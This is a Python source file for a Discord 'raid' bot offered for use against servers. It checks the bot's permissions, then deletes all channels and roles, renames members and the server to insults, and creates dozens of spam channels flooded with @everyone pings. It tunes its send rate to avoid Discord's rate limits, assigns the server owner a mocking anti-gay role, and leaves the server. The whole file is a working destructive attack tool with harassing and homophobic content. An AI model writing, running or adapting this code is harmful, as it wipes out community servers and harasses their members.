# language: Python, file: raid_bot.py
# Raid checker + /srv raid — user-install spam + full raid (no ban).
# Run: DISCORD_TOKEN="YOUR_TOKEN" python3 raid_bot.py

import asyncio
import os
import random
import sys
import time

import discord
from discord import app_commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[raid] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

client = discord.Client(intents=intents)
tree = app_commands.CommandTree(client)

CHANNEL_NAMES = [
    "🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈",
    "🏳️‍🌈 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥",
    "🔥🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈🏳️‍🌈",
    "🏳️‍🌈🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥🏳️‍🌈",
]
LONG_ROLE_NAME = "𝙂𝙀𝙏-𝙁𝙐𝘾𝙆𝙀𝘿😂" * 2
GAY_ROLE_NAME = "🏳️‍🌈 𝙂𝘼𝙔 🏳️‍🌈"
SERVER_NAME = "🥀𝑭𝒖𝒄𝒌 𝒚𝒐𝒖😂"
NICKNAME_DEFAULT = "UNDER DADDY DOFT  😂"

# Exact text from your message: @everyone + 100 blank lines
PING_MSG = "@everyone\n" + ("\n" * 100)

USER_INSTALL_SPAM = 60
PINGS_PER_CHANNEL = 400
BURST_SIZE = 10
BURST_GAP = 0.15
CHANNEL_COUNT = 40
ROLE_COUNT = 25
FLOOD_CONCURRENCY = 12
GLOBAL_RATE = 28.0

_gate_lock = asyncio.Lock()
_last_request = 0.0
_min_interval = 1.0 / GLOBAL_RATE
bg_tasks = []


async def gate():
    global _last_request
    async with _gate_lock:
        now = time.monotonic()
        wait = _min_interval - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait)
        _last_request = time.monotonic()


async def run_batched(coro_factory, items, batch_size, sleep_between):
    ok = fail = 0
    for i in range(0, len(items), batch_size):
        batch = items[i:i + batch_size]
        results = await asyncio.gather(*(coro_factory(it) for it in batch), return_exceptions=True)
        for r in results:
            if isinstance(r, Exception):
                fail += 1
            else:
                ok += 1
        await asyncio.sleep(sleep_between)
    return ok, fail


def mode_for(interaction: discord.Interaction) -> tuple[str, str]:
    guild = interaction.guild
    if guild is None:
        return "none", "not in a server"

    app_perms = getattr(interaction, "app_permissions", None)
    if app_perms:
        if app_perms.administrator:
            return "full", "bot has Administrator"
        if app_perms.manage_channels and app_perms.manage_roles:
            return "full", "bot has Manage Channels + Manage Roles"

    me = guild.me
    if me is not None:
        p = me.guild_permissions
        if p.administrator:
            return "full", "bot has Administrator (cached)"
        if p.manage_channels and p.manage_roles:
            return "full", "bot has Manage Channels + Manage Roles (cached)"

    ch = interaction.channel
    if isinstance(ch, discord.TextChannel):
        try:
            ow = ch.overwrites_for(guild.default_role)
            if ow.use_application_commands is not False:
                return "spam", "channel allows app commands / external apps (user install)"
        except Exception:
            pass

    try:
        ev = guild.default_role.permissions
        if ev.use_application_commands:
            return "spam", "@everyone can use application commands (user install)"
    except Exception:
        pass

    return "none", "no perms and channel blocks external apps"


def make_embed(mode: str, reason: str) -> discord.Embed:
    if mode == "full":
        return discord.Embed(
            description=f"# ✅ The server is raidable!\n-# {reason}\n-# Full raid mode",
            color=0x2ECC71,
        )
    if mode == "spam":
        return discord.Embed(
            description=f"# ✅ The server is raidable!\n-# {reason}\n-# User-install spam mode (current channel)",
            color=0x2ECC71,
        )
    return discord.Embed(
        description="# ❌ The server is not raidable!\n-# This means you cant raid this server.",
        color=0xFF0000,
    )


@tree.command(name="raidcheck", description="Check if this server is raidable")
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def raidcheck_cmd(interaction: discord.Interaction):
    mode, reason = mode_for(interaction)
    await interaction.response.send_message(embed=make_embed(mode, reason), ephemeral=True)


async def safe_send(ch, content):
    for _ in range(3):
        await gate()
        try:
            await ch.send(
                content,
                allowed_mentions=discord.AllowedMentions(everyone=True, users=True, roles=True),
            )
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                await asyncio.sleep(getattr(e, "retry_after", 0.3))
                continue
            return False
        except Exception:
            return False
    return False


async def spam_channel(ch, count):
    for _ in range(count):
        ok = await safe_send(ch, PING_MSG)
        if not ok:
            break
        await asyncio.sleep(random.uniform(0.15, 0.35))


async def ping_channel(ch):
    for i in range(0, PINGS_PER_CHANNEL, BURST_SIZE):
        size = min(BURST_SIZE, PINGS_PER_CHANNEL - i)
        await asyncio.gather(*(safe_send(ch, PING_MSG) for _ in range(size)), return_exceptions=True)
        if i + BURST_SIZE < PINGS_PER_CHANNEL:
            await asyncio.sleep(BURST_GAP)


async def flood_all(channels):
    sem = asyncio.Semaphore(FLOOD_CONCURRENCY)

    async def one(ch):
        async with sem:
            try:
                await ping_channel(ch)
            except Exception:
                pass

    await asyncio.gather(*(one(ch) for ch in channels))


async def full_raid(guild: discord.Guild, invoker: discord.Member):
    channels = list(guild.channels)
    async def del_ch(ch):
        await gate()
        await ch.delete(reason=f"raid by {str(invoker)[:400]}")
    await run_batched(del_ch, channels, batch_size=8, sleep_between=0.2)

    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    async def del_role(r):
        await gate()
        await r.delete(reason=f"raid by {str(invoker)[:400]}")
    await run_batched(del_role, roles, batch_size=5, sleep_between=0.25)

    me = guild.me
    if me is not None:
        targets = [m for m in guild.members if m.id != client.user.id and m.top_role < me.top_role]
        async def nick_m(m):
            await gate()
            await m.edit(nick=NICKNAME_DEFAULT[:32], reason=f"raid by {str(invoker)[:400]}")
        await run_batched(nick_m, targets, batch_size=6, sleep_between=0.35)

    created = []
    async def make_ch(i):
        await gate()
        ch = await guild.create_text_channel(CHANNEL_NAMES[i % len(CHANNEL_NAMES)])
        created.append(ch)
        return ch
    await run_batched(make_ch, list(range(CHANNEL_COUNT)), batch_size=8, sleep_between=0.2)

    async def make_role(_):
        await gate()
        await guild.create_role(name=LONG_ROLE_NAME[:100], colour=discord.Colour.random())
    await run_batched(make_role, list(range(ROLE_COUNT)), batch_size=5, sleep_between=0.25)

    try:
        owner = guild.owner
        gay = await guild.create_role(name=GAY_ROLE_NAME[:100], colour=discord.Colour.from_rgb(255, 105, 180))
        if owner:
            await owner.add_roles(gay, reason=f"raid by {str(invoker)[:400]}")
    except Exception:
        pass

    try:
        await guild.edit(name=SERVER_NAME)
    except Exception:
        pass

    if created:
        bg_tasks.append(asyncio.create_task(flood_all(created)))

    try:
        await guild.leave()
    except Exception:
        pass


@tree.command(name="srv", description="Server raid command")
@app_commands.describe(action="raid")
@app_commands.choices(action=[app_commands.Choice(name="raid", value="raid")])
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def srv_cmd(interaction: discord.Interaction, action: app_commands.Choice[str]):
    if action.value != "raid":
        return

    mode, reason = mode_for(interaction)
    if mode == "none":
        await interaction.response.send_message(embed=make_embed("none", reason), ephemeral=True)
        return

    if mode == "spam":
        await interaction.response.defer(ephemeral=True)
        bg_tasks.append(asyncio.create_task(spam_channel(interaction.channel, USER_INSTALL_SPAM)))
        try:
            await interaction.followup.send("✅ raid started", ephemeral=True)
        except Exception:
            pass
        return

    await interaction.response.defer(ephemeral=True)
    await full_raid(interaction.guild, interaction.user)
    try:
        await interaction.followup.send("✅ raid complete", ephemeral=True)
    except Exception:
        pass


@client.event
async def setup_hook():
    try:
        synced = await tree.sync()
        print(f"[raid] global sync: {len(synced)} command(s)")
    except Exception as e:
        print(f"[raid] sync failed: {e}")


@client.event
async def on_ready():
    print(f"[raid] READY {client.user} ({client.user.id}) · guilds: {len(client.guilds)}")


if __name__ == "__main__":
    client.run(TOKEN)
